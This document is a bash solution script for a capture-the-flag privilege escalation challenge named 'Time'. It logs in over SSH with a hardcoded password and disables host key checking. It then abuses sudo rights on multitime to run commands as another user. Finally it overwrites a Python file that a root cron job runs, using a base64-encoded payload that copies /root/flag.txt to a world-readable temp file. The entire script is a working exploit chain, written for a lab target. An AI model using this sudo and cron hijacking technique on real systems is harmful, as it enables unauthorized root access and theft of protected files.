#!/bin/bash

# Web: Privilege Escalation: Time
# Usage: ./solution.sh [ip] [port]

set -euo pipefail

passwd="EDBVCjNFAAzYedCX"
username="time"
ip="${1:-127.0.0.1}"
port="${2:-2023}"

if ! command -v sshpass >/dev/null 2>&1; then
    echo "sshpass is required" >&2
    exit 1
fi

SSH_OPTS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null)

run_ssh() {
    sshpass -p"$passwd" ssh "${SSH_OPTS[@]}" "$username@$ip" -p "$port" "$@"
}

echo "[*] Escalating to wormhole via multitime..."
run_ssh "echo '$passwd' | sudo -S -u wormhole /usr/bin/multitime /bin/sh -c 'id'"

echo "[*] Overwriting /home/wormhole/time-travel.py..."
# The root cron job reads this file. Instead of a reverse shell, copy the
# flag to a world-readable location so the script can run unattended.
payload=$(cat <<'PY'
import os
import shutil

shutil.copyfile("/root/flag.txt", "/tmp/.time_flag")
os.chmod("/tmp/.time_flag", 0o644)
PY
)
payload_b64=$(printf '%s' "$payload" | base64 | tr -d '\n')
run_ssh "echo '$passwd' | sudo -S -u wormhole /usr/bin/multitime /bin/sh -c 'echo $payload_b64 | base64 -d > /home/wormhole/time-travel.py'"

echo "[*] Waiting up to 70 seconds for the root cron job..."
flag_output=$(run_ssh 'for _ in $(seq 1 35); do if [ -s /tmp/.time_flag ]; then cat /tmp/.time_flag; exit 0; fi; sleep 2; done; exit 1') || true

flag=$(printf '%s\n' "$flag_output" | grep -oE 'SSS\{[^}]+\}' | head -n1 || true)
if [ -n "$flag" ]; then
    echo "Flag: $flag"
else
    echo "[!] Timed out waiting for the flag." >&2
    exit 1
fi
